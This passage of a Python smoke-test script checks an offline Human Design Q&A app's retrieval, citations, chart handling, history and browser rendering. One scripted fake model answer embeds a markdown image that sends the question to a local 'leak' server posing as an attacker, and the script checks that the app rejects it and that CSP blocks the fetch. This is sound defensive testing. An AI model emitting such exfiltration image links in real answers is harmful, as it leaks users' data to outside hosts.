"""Offline smoke check of the real focused Q&A flow and web app.

Builds a synthetic PDF and a temporary hybrid index, then runs the checks listed
in docs/verification.md through the real PDF extraction, chunking, Chroma, BM25,
RRF, prompt rendering, answer validation and web app. Only the embedding model,
the answer model and Vision extraction are deterministic fakes. It never reads
.env, production indexes or private charts, and calls no provider.

    uv run python scripts/smoke_offline.py            # pipeline and web app checks
    uv run python scripts/smoke_offline.py --browser  # also drive headless Chrome

The exit status is 0 only when every check passes. Output names statuses, error
codes and citation IDs, never passages or prompts.
"""

from __future__ import annotations

import argparse
import base64
import contextlib
import hashlib
import importlib.util
import json
import math
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from collections.abc import Callable, Generator
from contextlib import contextmanager
from dataclasses import dataclass, field, replace
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pymupdf
import uvicorn
from llama_index.core.base.embeddings.base import BaseEmbedding

from human_design.rag.bm25 import load_bm25_retriever
from human_design.rag.config import AppConfig, load_config
from human_design.rag.hybrid_index import build_hybrid_index, load_manifest
from human_design.rag.reranker import NoOpReranker
from human_design.rag.retriever import load_dense_retriever
from human_design.reading import ChartQuestionRequest, KnowledgeQuestionRequest, ReadingPipeline
from human_design.reading.conversations import ConversationStore
from human_design.reading.generator import generate_answer, rewrite_question
from human_design.reading.models import AnswerResult, ConversationTurn, PromptContext
from human_design.reading.pipeline import ReadingPipelineError
from human_design.vision.constants import PLANETARY_FIELDS, UNRESOLVED_BASIC_INFO_VALUES
from human_design.vision.interpreter import interpret_bodygraph
from human_design.vision.models import BodyGraphExtractionResult
from human_design.vision.parser import parse_bodygraph_raw_extraction_json
from human_design.vision.validation import validate_bodygraph_extraction


_REPO = Path(__file__).resolve().parents[1]
_WEB_APP = _REPO / "scripts/web_app.py"
_CHART_RESPONSE = _REPO / "tests/fixtures/bodygraph/test1_raw_response.json"
_CHART_IMAGE = _REPO / "tests/fixtures/bodygraph/test1.png"
# Never fetched outside --browser; port 9 is the discard service.
_LEAK_PLACEHOLDER = "http://127.0.0.1:9/leak.png"

# Real books contain heading-only and page-number-only pages. Both shapes once failed
# valid answers as private_output, so the corpus keeps them next to normal passages.
_PAGES = (
    "Projector",
    "5",
    "The Projector type is designed to guide others and to recognize their gifts. "
    "The strategy is to wait for the invitation before sharing guidance.",
    "Sacral Authority responds in the moment with a gut sound. Generators with a "
    "defined Sacral Center use this response to decide.",
    "Emotional Authority means waiting through the emotional wave before deciding. "
    "Clarity comes over time rather than in the moment.",
    "Gate 5 is the Gate of Fixed Rhythms in the Sacral Center. It describes waiting "
    "patterns and consistent daily habits.",
    "Channel 24-61 connects the Head Center and the Ajna Center. It describes inspiration turning into inner knowing.",
)

_DECISION = "How should I make decisions?"
_PROFILE = "What is my Profile?"
_GROUPED = "What is Emotional Authority?"
_EXFILTRATION = "What is Sacral Authority?"
# A follow-up that names no topic; the fake rewrite model restates it as _PROFILE.
_FOLLOW_UP = "And what does it say about how I learn?"


def _scripted_answers(leak_url: str) -> dict[str, tuple[str, list[str]]]:
    """Fake model output per question, in shapes real models produce."""
    return {
        "What is a Projector?": ("Projectors guide others and wait for the invitation [S1].", ["S1"]),
        "What does Gate 5 mean?": ("Gate 5 describes fixed rhythms and steady habits [S1].", ["S1"]),
        _GROUPED: ("Emotional Authority means waiting through the wave before deciding [S1, S2].", ["S1", "S2"]),
        _EXFILTRATION: (
            "Sacral Authority is a gut response in the moment [S1].\n\n"
            f"![chart]({leak_url}?q=Sacral-Authority-question)",
            ["S1"],
        ),
        "How is Sacral Authority different?": ("It responds in the moment [S1]. See [S9].", ["S1"]),
        _DECISION: ("Your Type, Authority and Strategy can guide reflective decisions [S1].", ["S1"]),
        _PROFILE: ("Your Profile describes a reflective learning style [S1].", ["S1"]),
        "What is my authority?": ("The chart facts do not include an Authority [S1].", ["S1"]),
    }


def _hash_vector(text: str) -> list[float]:
    vector = [0.0] * 63 + [0.01]  # never all zero, so cosine distance stays defined
    for word in re.findall(r"\w+", text.casefold()):
        vector[int.from_bytes(hashlib.sha256(word.encode()).digest()[:4], "big") % 63] += 1.0
    norm = math.sqrt(sum(value * value for value in vector))
    return [value / norm for value in vector]


class _HashEmbedding(BaseEmbedding):
    """Deterministic bag-of-words vectors, so dense ranking depends on shared words."""

    @classmethod
    def class_name(cls) -> str:
        return "OfflineSmokeHashEmbedding"

    def _get_query_embedding(self, query: str) -> list[float]:
        return _hash_vector(query)

    def _get_text_embedding(self, text: str) -> list[float]:
        return _hash_vector(text)

    async def _aget_query_embedding(self, query: str) -> list[float]:
        return _hash_vector(query)

    async def _aget_text_embedding(self, text: str) -> list[float]:
        return _hash_vector(text)


# Each fake reply reports 1,200 input and 300 output tokens, as a real reply's usage would.
_FAKE_USAGE = SimpleNamespace(
    input_tokens=1200,
    input_tokens_details=SimpleNamespace(cached_tokens=0),
    output_tokens=300,
    output_tokens_details=SimpleNamespace(reasoning_tokens=0),
)


class _AnswerModel:
    """Fake Responses client; ``_test_only`` is the generator's offline test hook."""

    _test_only = True

    def __init__(self, payload: dict[str, object]) -> None:
        self._payload = payload
        self.responses: Any = self

    def create(self, **_request: object) -> SimpleNamespace:
        return SimpleNamespace(status="completed", output_text=json.dumps(self._payload), usage=_FAKE_USAGE)

    def close(self) -> None:
        pass


@dataclass
class _Recorder:
    """Prompt contexts the fake model received, for checks on what reached the prompt."""

    prompts: list[PromptContext] = field(default_factory=list)
    rewrites: list[tuple[str, tuple[ConversationTurn, ...]]] = field(default_factory=list)


@dataclass(frozen=True)
class Check:
    """One smoke result; feature is the ID in docs/verification.md."""

    feature: str
    name: str
    passed: bool
    detail: str


def _offline_config(work_dir: Path) -> AppConfig:
    # An explicit empty env never reads .env or process opt-ins, and holds no keys.
    return replace(
        load_config(env={}),
        pdf_dir=work_dir / "pdfs",
        index_dir=work_dir / "index",
        generation_model="offline-smoke-model",
    )


def _embedding_opt_in(config: AppConfig) -> AppConfig:
    # Satisfies only the build/load opt-in checks. The embedding model is always
    # injected, so no provider client is constructed with this placeholder.
    return replace(config, real_embeddings=True, openai_api_key="offline-placeholder")


def build_offline_index(work_dir: Path) -> AppConfig:
    """Write the synthetic PDF and build a real hybrid index in a new directory."""
    config = _offline_config(work_dir)
    config.pdf_dir.mkdir(parents=True)
    document = pymupdf.open()
    for text in _PAGES:
        document.new_page().insert_textbox(pymupdf.Rect(72, 72, 540, 770), text, fontsize=11)
    document.save(config.pdf_dir / "synthetic_smoke_book.pdf")
    build_hybrid_index(_embedding_opt_in(config), embed_model=_HashEmbedding())
    return config


def offline_pipeline(
    config: AppConfig,
    recorder: _Recorder,
    *,
    leak_url: str = _LEAK_PLACEHOLDER,
    extractor: Callable[[Path], BodyGraphExtractionResult] | None = None,
) -> ReadingPipeline:
    """The real pipeline over the offline index, with fake embedding, model and Vision."""
    answers = _scripted_answers(leak_url)

    def rewrite(question: str, turns: tuple[ConversationTurn, ...], rewrite_config: AppConfig) -> str:
        recorder.rewrites.append((question, turns))
        standalone = {_FOLLOW_UP: _PROFILE}.get(question, question)
        return rewrite_question(
            question, turns, rewrite_config, client=_AnswerModel({"standalone_question": standalone})
        )

    def generate(prompt: PromptContext, generation_config: AppConfig) -> AnswerResult:
        recorder.prompts.append(prompt)
        answer, used = answers[prompt.resolved_question or prompt.user_question]
        payload = {
            "answer_markdown": answer,
            "used_source_ids": used,
            "used_chart_fact_paths": [fact.source_path for fact in prompt.chart_facts],
            "limitations": [],
        }
        return generate_answer(prompt, generation_config, client=_AnswerModel(payload))

    manifest = load_manifest(config.index_dir / "manifest.json")
    return ReadingPipeline(
        config=config,
        dense_retriever=load_dense_retriever(_embedding_opt_in(config), embed_model=_HashEmbedding()),
        sparse_retriever=load_bm25_retriever(config.index_dir / "bm25", manifest.ingestion_id),
        reranker=NoOpReranker(),
        generator=generate,
        extractor=extractor,
        rewriter=rewrite,
    )


def _chart(edit: Callable[[dict[str, Any]], None] | None = None) -> BodyGraphExtractionResult:
    payload = json.loads(_CHART_RESPONSE.read_text(encoding="utf-8"))
    if edit is not None:
        edit(payload)
    parsed = parse_bodygraph_raw_extraction_json(json.dumps(payload))
    interpreted = interpret_bodygraph(parsed.raw_vision)
    return BodyGraphExtractionResult(
        parsed.raw_vision,
        interpreted.derived_chart_data,
        validate_bodygraph_extraction(parse_result=parsed, interpretation_result=interpreted),
    )


def _head_ajna_only(payload: dict[str, Any]) -> None:
    """Gates 24 and 61 only: a Projector whose Authority the rules cannot derive."""
    for column in ("personality", "design"):
        for index, planet in enumerate(PLANETARY_FIELDS):
            payload[column][planet] = f"{(24, 61)[index % 2]}.{index % 6 + 1}"
    payload.update(
        visually_defined_centers=["Head", "Ajna"],
        visually_active_gates=[24, 61],
        visible_colored_channels=["24-61"],
        uncertain_items=[],
    )


def _missing_personality_sun(payload: dict[str, Any]) -> None:
    payload["personality"]["sun"] = None


def _outcome(result: AnswerResult | None, error_code: str | None) -> str:
    if result is None:
        return f"error={error_code}"
    return f"status={result.status.value} citations={[c.citation_id for c in result.citations]}"


_Verify = Callable[[AnswerResult | None, PromptContext | None], str | None]


def run_pipeline_checks(config: AppConfig) -> list[Check]:
    """Ask each scripted question through the real pipeline and compare outcomes."""
    recorder = _Recorder()
    pipeline = offline_pipeline(config, recorder)
    checks: list[Check] = []

    def ask(
        feature: str,
        name: str,
        question: str,
        expected: str,
        *,
        chart: BodyGraphExtractionResult | None = None,
        verify: _Verify | None = None,
    ) -> None:
        asked = len(recorder.prompts)
        result, error_code = None, None
        try:
            result = (
                pipeline.answer_knowledge_question(KnowledgeQuestionRequest(question))
                if chart is None
                else pipeline.answer_chart_question(ChartQuestionRequest(question, chart))
            )
        except ReadingPipelineError as exc:
            match = re.search(r"\[(\w+)\]", str(exc))
            error_code = match[1] if match else "pipeline_error"
        prompt = recorder.prompts[-1] if len(recorder.prompts) > asked else None
        detail = _outcome(result, error_code)
        problem = None if detail == expected else f"expected {expected}"
        if problem is None and verify is not None:
            problem = verify(result, prompt)
        checks.append(Check(feature, name, problem is None, detail if problem is None else f"{detail}; {problem}"))

    def repeats_a_whole_source(result: AnswerResult | None, prompt: PromptContext | None) -> str | None:
        # The scenario only proves something if the answer contains a complete final passage.
        echoed = (
            result is not None
            and prompt is not None
            and any(source.chunk.text.strip() in result.answer_markdown for source in prompt.sources)
        )
        return None if echoed else "precondition: the answer repeats no whole final source"

    def model_not_called(_result: AnswerResult | None, prompt: PromptContext | None) -> str | None:
        return None if prompt is None else "the answer model was called"

    def decision_facts(result: AnswerResult | None, _prompt: PromptContext | None) -> str | None:
        fields = {fact.field for fact in result.chart_facts_used} if result else set()
        return None if fields == {"type", "authority", "strategy"} else f"chart facts used: {sorted(fields)}"

    def no_unresolved_fact(_result: AnswerResult | None, prompt: PromptContext | None) -> str | None:
        if prompt is None:
            return "the answer model was not called"
        leaked = [fact.field for fact in prompt.chart_facts if fact.value in UNRESOLVED_BASIC_INFO_VALUES]
        return f"unresolved facts reached the prompt: {leaked}" if leaked else None

    ask("F1", "Knowledge answer cites its source", "What is a Projector?", "status=ok citations=['S1']")
    ask("F2", "Grouped [S1, S2] cites both sources", _GROUPED, "status=ok citations=['S1', 'S2']")
    ask(
        "F3",
        "Short page among sources is not a private echo",
        "What does Gate 5 mean?",
        "status=ok citations=['S1']",
        verify=repeats_a_whole_source,
    )
    ask("F4", "Markdown image in an answer is rejected", _EXFILTRATION, "error=unsafe_markdown")
    ask("F5", "Unknown citation is rejected", "How is Sacral Authority different?", "error=unknown_citation")
    ask(
        "F6",
        "Full-reading request asks for focus",
        "Give me a complete reading of my chart",
        "status=needs_focus citations=[]",
        verify=model_not_called,
    )
    ask(
        "F7",
        "Chart question uses the selected chart facts",
        _DECISION,
        "status=ok citations=['S1']",
        chart=_chart(),
        verify=decision_facts,
    )
    ask(
        "F8",
        "Underivable Authority never reaches the prompt",
        "What is my authority?",
        "status=ok citations=['S1']",
        chart=_chart(_head_ajna_only),
        verify=no_unresolved_fact,
    )
    ask(
        "F9",
        "Invalid chart stops before retrieval",
        _DECISION,
        "status=invalid_chart citations=[]",
        chart=_chart(_missing_personality_sun),
        verify=model_not_called,
    )
    return checks


def _web_app_module() -> Any:
    """Load scripts/web_app.py, a script rather than an installed module."""
    name = "hd_smoke_web_app"
    if name not in sys.modules:
        spec = importlib.util.spec_from_file_location(name, _WEB_APP)
        assert spec is not None and spec.loader is not None
        module = importlib.util.module_from_spec(spec)
        sys.modules[name] = module  # dataclasses resolve the module while it loads
        spec.loader.exec_module(module)
    return sys.modules[name]


def run_web_checks(config: AppConfig) -> list[Check]:
    """Call the real web app routes in process (FastAPI TestClient) over the real pipeline."""
    from fastapi.testclient import TestClient

    recorder = _Recorder()
    chart = _chart()
    extractions: list[str] = []

    def extract(image_path: Path) -> BodyGraphExtractionResult:
        extractions.append(image_path.suffix)
        return chart

    with tempfile.TemporaryDirectory(prefix="hd-smoke-history-") as history:
        store = ConversationStore(Path(history) / "web_app.sqlite3")
        app = _web_app_module().create_app(store, lambda: offline_pipeline(config, recorder, extractor=extract))
        return _web_checks(TestClient(app), extractions, recorder, chart)


def _web_checks(
    client: Any, extractions: list[str], recorder: _Recorder, chart: BodyGraphExtractionResult
) -> list[Check]:
    def ask(
        question: str, image: tuple[str, bytes, str] | None = None, conversation: str | None = None
    ) -> tuple[int, dict[str, Any]]:
        data = {"question": question} | ({"conversation_id": conversation} if conversation else {})
        response = client.post("/api/answer", data=data, files={"image": image} if image else None)
        return response.status_code, response.json()

    checks: list[Check] = []
    status, body = ask(_GROUPED)
    listed = [citation["id"] for citation in body.get("message", {}).get("answer", {}).get("citations", [])]
    checks.append(
        Check(
            "F2",
            "Web app lists every grouped citation",
            status == 200 and listed == ["S1", "S2"],
            f"http={status} sources={listed}",
        )
    )

    status, body = ask(_EXFILTRATION)
    rejected = "[unsafe_markdown]" in body.get("error", "")
    checks.append(
        Check(
            "F4",
            "Web app returns unsafe_markdown and no answer",
            status == 500 and rejected and "message" not in body,
            f"http={status} unsafe_markdown={rejected}",
        )
    )

    image = ("chart.png", _CHART_IMAGE.read_bytes(), "image/png")
    first, body = ask(_DECISION, image)
    conversation = body.get("conversation", {}).get("id")
    second, _ = ask(_PROFILE, conversation=conversation)
    checks.append(
        Check(
            "F10",
            "Next question in the conversation skips extraction",
            first == second == 200 and len(extractions) == 1,
            f"http={first},{second} extractions={len(extractions)}",
        )
    )

    listed = [entry["id"] for entry in client.get("/api/conversations").json()["conversations"]]
    opened = client.get(f"/api/conversations/{conversation}").json().get("messages", [])
    checks.append(
        Check(
            "F15",
            "History lists conversations and reopens their answers",
            len(listed) == 2 and listed[0] == conversation and [m["question"] for m in opened] == [_DECISION, _PROFILE],
            f"conversations={len(listed)} reopened_messages={len(opened)}",
        )
    )

    # Each fake reply reports 1,500 tokens; the follow-up adds its rewrite request.
    usage = [m["answer"]["usage"] for m in opened]
    tokens = [re.sub(r"^\d+\.\d s · ", "", text or "") for text in usage]
    checks.append(
        Check(
            "F18",
            "Saved answers keep their time and token totals",
            tokens == ["1,500 tokens", "3,000 tokens"],
            f"usage={usage}",
        )
    )

    summary = client.get(f"/api/conversations/{conversation}").json().get("chart") or {}
    channels = summary.get("channels", [])
    checks.append(
        Check(
            "F17",
            "Conversation shows its saved chart facts",
            summary.get("name") == "chart.png"
            and set(channels) == set(chart.derived_chart_data.active_channels)
            and any(fact["label"] == "Profile" for fact in summary.get("basics", [])),
            f"name={summary.get('name')} channels={len(channels)}",
        )
    )

    status, body = ask(_FOLLOW_UP, conversation=conversation)
    answer = body.get("message", {}).get("answer", {})
    question, turns = recorder.rewrites[-1] if recorder.rewrites else ("", ())
    prompt = recorder.prompts[-1]
    facts = [fact["label"] for fact in answer.get("chart_facts", [])]
    checks.append(
        Check(
            "F16",
            "Follow-up is answered as its standalone question",
            status == 200
            and question == _FOLLOW_UP
            and [t.question for t in turns] == [_DECISION, _PROFILE]
            and not any("[S" in t.answer for t in turns)
            and answer.get("resolved_question") == _PROFILE
            and prompt.user_question == _FOLLOW_UP
            and prompt.history == turns
            and facts == ["Profile"],
            f"http={status} turns={len(turns)} resolved={answer.get('resolved_question') == _PROFILE} facts={facts}",
        )
    )
    return checks


# Optional browser checks: the real app in a local uvicorn server, driven by headless
# Chrome over the DevTools pipe. A local server records any image the page fetches.


class _LeakServer:
    """Local HTTP server that records request paths, standing in for an attacker."""

    def __init__(self) -> None:
        self.paths: list[str] = []
        paths = self.paths

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                paths.append(self.path)
                self.send_response(404)
                self.end_headers()

            def log_message(self, format: str, *args: object) -> None:
                pass

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self._server.server_address[1]}/leak.png"

    def __enter__(self) -> _LeakServer:
        threading.Thread(target=self._server.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *_exc: object) -> None:
        self._server.shutdown()
        self._server.server_close()


class _Chrome:
    """Headless Chrome controlled over --remote-debugging-pipe (fds 3 and 4)."""

    def __init__(self, executable: str, profile: Path) -> None:
        command_read, self._command_write = os.pipe()
        self._reply_read, reply_write = os.pipe()

        def map_pipes() -> None:
            # In the child: move both ends above 4 first so the dup2 calls cannot clobber
            # each other, then place them at 3 and 4. dup2 copies are inheritable, while
            # Python's other descriptors are not (PEP 446), so exec keeps only these.
            high_command, high_reply = os.dup2(command_read, 100), os.dup2(reply_write, 101)
            os.dup2(high_command, 3)
            os.dup2(high_reply, 4)
            os.close(high_command)
            os.close(high_reply)

        self._process = subprocess.Popen(
            [
                executable,
                "--headless=new",
                "--remote-debugging-pipe",
                f"--user-data-dir={profile}",
                "--no-first-run",
                "--no-default-browser-check",
                "--disable-background-networking",
                "--disable-component-update",
                "--disable-sync",
                "--window-size=900,1400",
                "about:blank",
            ],
            close_fds=False,
            preexec_fn=map_pipes,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        os.close(command_read)
        os.close(reply_write)
        self._buffer = b""
        self._next_id = 0
        self._session: str | None = None
        try:
            target = next(t for t in self._send("Target.getTargets")["targetInfos"] if t["type"] == "page")
            self._session = self._send("Target.attachToTarget", {"targetId": target["targetId"], "flatten": True})[
                "sessionId"
            ]
        except Exception:
            self.close()
            raise

    def _send(self, method: str, params: dict[str, object] | None = None) -> dict[str, Any]:
        self._next_id += 1
        message: dict[str, object] = {"id": self._next_id, "method": method, "params": params or {}}
        if self._session is not None:
            message["sessionId"] = self._session
        os.write(self._command_write, json.dumps(message).encode() + b"\0")
        while True:
            while b"\0" not in self._buffer:
                chunk = os.read(self._reply_read, 1 << 16)
                if not chunk:
                    raise RuntimeError("Chrome closed the DevTools pipe")
                self._buffer += chunk
            raw, self._buffer = self._buffer.split(b"\0", 1)
            reply = json.loads(raw)
            if reply.get("id") == self._next_id:
                if "error" in reply:
                    raise RuntimeError(f"DevTools {method} failed: {reply['error'].get('message')}")
                return reply["result"]

    def evaluate(self, expression: str) -> Any:
        return self._send("Runtime.evaluate", {"expression": expression, "returnByValue": True})["result"].get("value")

    def wait_for(self, expression: str, timeout: float = 60.0) -> bool:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if self.evaluate(expression):
                return True
            time.sleep(0.25)
        return False

    def open(self, url: str) -> None:
        self._send("Page.navigate", {"url": url})
        if not self.wait_for("document.readyState === 'complete' && !!document.getElementById('question')"):
            raise RuntimeError("The web form did not load")

    def ask(self, question: str, done: str) -> bool:
        self.evaluate("(() => { const t = document.getElementById('question'); t.focus(); t.select(); })()")
        for kind in ("keyDown", "keyUp"):
            self._send(
                "Input.dispatchKeyEvent",
                {"type": kind, "key": "Backspace", "code": "Backspace", "windowsVirtualKeyCode": 8},
            )
        self._send("Input.insertText", {"text": question})
        self.evaluate("document.getElementById('send').click()")
        finished = self.wait_for(done)
        time.sleep(1.5)  # leave time for any rendered image to be fetched
        return finished

    def text(self) -> str:
        return str(self.evaluate("document.getElementById('messages').innerText"))

    def citations(self) -> list[str]:
        return list(
            self.evaluate("[...document.querySelectorAll('#messages .source-list .cite')].map(e => e.textContent)")
        )

    def emulate(self, *, dark: bool = False, mobile: bool = False) -> None:
        # Reduced motion turns off the page's transitions, so screenshots never catch a fade.
        features = [
            {"name": "prefers-color-scheme", "value": "dark" if dark else "light"},
            {"name": "prefers-reduced-motion", "value": "reduce"},
        ]
        self._send("Emulation.setEmulatedMedia", {"features": features})
        if mobile:
            metrics = {"width": 390, "height": 844, "deviceScaleFactor": 2, "mobile": True}
            self._send("Emulation.setDeviceMetricsOverride", metrics)
        else:
            self._send("Emulation.clearDeviceMetricsOverride")

    def screenshot(self, path: Path) -> None:
        data = self._send("Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True})["data"]
        path.write_bytes(base64.b64decode(data))

    def close(self) -> None:
        self._session = None  # Browser.close is a browser-level command
        with contextlib.suppress(OSError, RuntimeError):
            self._send("Browser.close")
        try:
            self._process.wait(timeout=10)
        except subprocess.TimeoutExpired:
            self._process.kill()
            self._process.wait()
        finally:
            os.close(self._command_write)
            os.close(self._reply_read)


def _find_chrome() -> str | None:
    candidates = [
        os.environ.get("HD_SMOKE_CHROME"),
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        "/Applications/Chromium.app/Contents/MacOS/Chromium",
        *map(shutil.which, ("google-chrome", "google-chrome-stable", "chromium", "chromium-browser")),
    ]
    return next((c for c in candidates if c and Path(c).is_file()), None)


@contextmanager
def _web_server(work_dir: Path, leak_url: str) -> Generator[str, None, None]:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    process = subprocess.Popen(
        [
            sys.executable,
            str(Path(__file__).resolve()),
            "--serve-app",
            str(work_dir),
            "--leak-url",
            leak_url,
            "--port",
            str(port),
        ],
        cwd=_REPO,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        deadline = time.monotonic() + 60
        while True:
            try:
                with urllib.request.urlopen(f"http://127.0.0.1:{port}/healthz", timeout=2):
                    break
            except OSError:
                if process.poll() is not None or time.monotonic() > deadline:
                    raise RuntimeError("The web server did not start") from None
                time.sleep(0.3)
        yield f"http://127.0.0.1:{port}/"
    finally:
        process.terminate()
        try:
            process.wait(timeout=10)
        except subprocess.TimeoutExpired:
            process.kill()
            process.wait()


def run_browser_checks(work_dir: Path) -> list[Check]:
    """Render answers in real Chrome; screenshots go to <work_dir>/screenshots."""
    executable = _find_chrome()
    if executable is None:
        return [Check("F4", "Browser checks", False, "Chrome not found; set HD_SMOKE_CHROME")]
    screenshots = work_dir / "screenshots"
    screenshots.mkdir()
    checks: list[Check] = []
    with _LeakServer() as leak, _web_server(work_dir, leak.url) as url:
        browser = _Chrome(executable, work_dir / "chrome-profile")
        try:
            browser.open(url)
            browser.emulate()  # light theme regardless of the system setting
            browser.screenshot(screenshots / "home.png")
            answered = browser.ask(_GROUPED, "!!document.querySelector('#messages .message-assistant .prose')")
            listed = browser.citations()
            usage = browser.evaluate("document.querySelector('#messages .answer-usage')?.innerText ?? ''")
            browser.screenshot(screenshots / "answer.png")
            browser.emulate(dark=True)
            browser.screenshot(screenshots / "answer_dark.png")
            browser.emulate(mobile=True)
            browser.screenshot(screenshots / "answer_mobile.png")
            browser.emulate()
            checks.append(
                Check(
                    "F2",
                    "Browser lists every grouped citation",
                    answered and listed == ["S1", "S2"],
                    f"sources={listed}",
                )
            )

            shown = browser.ask(_EXFILTRATION, "!!document.querySelector('#messages [role=alert]')")
            error_shown = shown and "unsafe_markdown" in browser.text()
            browser.screenshot(screenshots / "unsafe_markdown.png")
            # The leak server records requests (proved directly), yet the page cannot reach
            # it: the Content-Security-Policy blocks images from any other origin.
            with contextlib.suppress(urllib.error.HTTPError):  # it records the path, then answers 404
                urllib.request.urlopen(leak.url + "?probe=server", timeout=2).close()
            browser.evaluate(f"new Image().src = {json.dumps(leak.url + '?probe=page')}")
            time.sleep(1.0)
            recording = any("probe=server" in path for path in leak.paths)
            blocked = not any("probe=page" in path for path in leak.paths)
            fetched = [path for path in leak.paths if "probe=" not in path]
            checks.append(
                Check(
                    "F4",
                    "Browser fetches nothing; CSP blocks other origins",
                    error_shown and recording and blocked and not fetched,
                    f"error_shown={error_shown} csp_blocked={blocked} answer_fetches={len(fetched)}",
                )
            )

            # A fresh load lists the saved conversation; opening it restores the answer.
            # The failed question above was never saved.
            browser.open(url)
            listed = browser.wait_for("document.querySelectorAll('#history-list li').length === 1", 10)
            browser.evaluate("document.querySelector('#history-list .history-open').click()")
            restored = browser.wait_for(
                "document.querySelectorAll('#messages .message-user').length === 1 && "
                "!!document.querySelector('#messages .message-assistant .prose')",
                10,
            )
            reopened = browser.citations()
            reopened_usage = browser.evaluate("document.querySelector('#messages .answer-usage')?.innerText ?? ''")
            browser.screenshot(screenshots / "reopened.png")
            browser.emulate(mobile=True)
            browser.evaluate("document.getElementById('menu').click()")
            browser.screenshot(screenshots / "sidebar_mobile.png")
            browser.emulate()
            checks.append(
                Check(
                    "F15",
                    "Browser reopens the saved conversation after a reload",
                    listed and restored and reopened == ["S1", "S2"],
                    f"listed={listed} restored={restored} sources={reopened}",
                )
            )
            checks.append(
                Check(
                    "F18",
                    "Browser shows the answer's time and tokens, also reopened",
                    re.fullmatch(r"\d+\.\d s · 1,500 tokens", usage) is not None and reopened_usage == usage,
                    f"shown={usage!r} reopened={reopened_usage!r}",
                )
            )

            followed = browser.ask(
                _FOLLOW_UP, "document.querySelectorAll('#messages .message-assistant .prose').length === 2"
            )
            restated = browser.evaluate("document.querySelector('#messages .resolved')?.innerText ?? ''")
            browser.screenshot(screenshots / "follow_up.png")
            checks.append(
                Check(
                    "F16",
                    "Browser shows what a follow-up was answered as",
                    followed and _PROFILE in restated,
                    f"answered={followed} restated={_PROFILE in restated}",
                )
            )

            # A long conversation must scroll inside the thread with the composer in view.
            browser.evaluate(
                "(() => { const list = document.getElementById('messages'); const items = [...list.children];"
                " for (let i = 0; i < 12; i++) items.forEach(n => list.append(n.cloneNode(true))); })()"
            )
            layout = []
            for mobile in (False, True):
                browser.emulate(mobile=mobile)
                layout.append(
                    browser.evaluate(
                        "(() => { const t = document.getElementById('thread');"
                        " const c = document.getElementById('composer').getBoundingClientRect();"
                        " return t.scrollHeight > t.clientHeight && c.bottom <= innerHeight"
                        " && document.documentElement.scrollHeight <= innerHeight; })()"
                    )
                )
            browser.emulate()
            checks.append(
                Check(
                    "F15",
                    "Long conversation scrolls; composer stays in view",
                    all(layout),
                    f"desktop={layout[0]} phone={layout[1]}",
                )
            )

            # Attach a chart in a new chat, then open the saved chart panel.
            browser.evaluate("document.getElementById('new-chat').click()")
            browser.wait_for("document.getElementById('main').classList.contains('is-empty')", 5)
            node = browser._send("Runtime.evaluate", {"expression": "document.getElementById('image')"})
            browser._send(
                "DOM.setFileInputFiles", {"files": [str(_CHART_IMAGE)], "objectId": node["result"]["objectId"]}
            )
            browser.wait_for("!document.getElementById('attachment').hidden", 10)
            answered = browser.ask(
                _DECISION, "document.querySelectorAll('#messages .message-assistant .prose').length === 1"
            )
            browser.evaluate("document.getElementById('chart-badge').click()")
            opened = browser.wait_for("!document.getElementById('chart-panel').hidden", 5)
            shown = browser.evaluate(
                "[...document.querySelectorAll('#chart-panel .panel-section')]"
                ".find(s => s.querySelector('h3').textContent.startsWith('Channels'))"
                "?.querySelectorAll('.tag').length ?? 0"
            )
            browser.screenshot(screenshots / "chart_panel.png")
            browser.emulate(mobile=True)
            browser.screenshot(screenshots / "chart_panel_mobile.png")
            browser.emulate()
            expected = len(_chart().derived_chart_data.active_channels)
            checks.append(
                Check(
                    "F17",
                    "Browser panel lists the saved chart's facts",
                    answered and opened and shown == expected,
                    f"answered={answered} opened={opened} channels={shown}/{expected}",
                )
            )
        finally:
            browser.close()
    return checks


def _serve_app(work_dir: Path, leak_url: str, port: int) -> None:
    """Internal: serve the real web app over the offline pipeline for the browser checks."""
    config = _offline_config(work_dir)
    chart = _chart()
    app = _web_app_module().create_app(
        ConversationStore(work_dir / "web_app.sqlite3"),
        lambda: offline_pipeline(config, _Recorder(), leak_url=leak_url, extractor=lambda _path: chart),
    )
    uvicorn.run(app, host="127.0.0.1", port=port, log_level="warning", access_log=False)


def _run(work_dir: Path, browser: bool) -> int:
    print(f"Offline smoke: synthetic corpus and index in {work_dir}")
    config = build_offline_index(work_dir)
    checks = run_pipeline_checks(config) + run_web_checks(config)
    if browser:
        checks += run_browser_checks(work_dir)
    for check in checks:
        print(f"{'PASS' if check.passed else 'FAIL'} {check.feature:<4} {check.name:<50} {check.detail}")
    failed = sum(not check.passed for check in checks)
    print(f"{len(checks) - failed} passed, {failed} failed")
    if browser:
        print(f"Screenshots: {work_dir / 'screenshots'}")
    return 1 if failed else 0


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Offline smoke check of the real Q&A flow and web app.")
    parser.add_argument(
        "--browser", action="store_true", help="also render answers in headless Chrome and save screenshots"
    )
    parser.add_argument(
        "--work-dir",
        type=Path,
        help="new or empty directory that keeps the corpus, index and screenshots "
        "(default: a temporary directory, kept only with --browser)",
    )
    parser.add_argument("--serve-app", type=Path, help=argparse.SUPPRESS)
    parser.add_argument("--leak-url", default=_LEAK_PLACEHOLDER, help=argparse.SUPPRESS)
    parser.add_argument("--port", type=int, default=0, help=argparse.SUPPRESS)
    args = parser.parse_args(argv)
    if args.serve_app is not None:
        _serve_app(args.serve_app, args.leak_url, args.port)
        return 0
    if args.work_dir is not None:
        if args.work_dir.exists() and any(args.work_dir.iterdir()):
            parser.error("--work-dir must be new or empty")
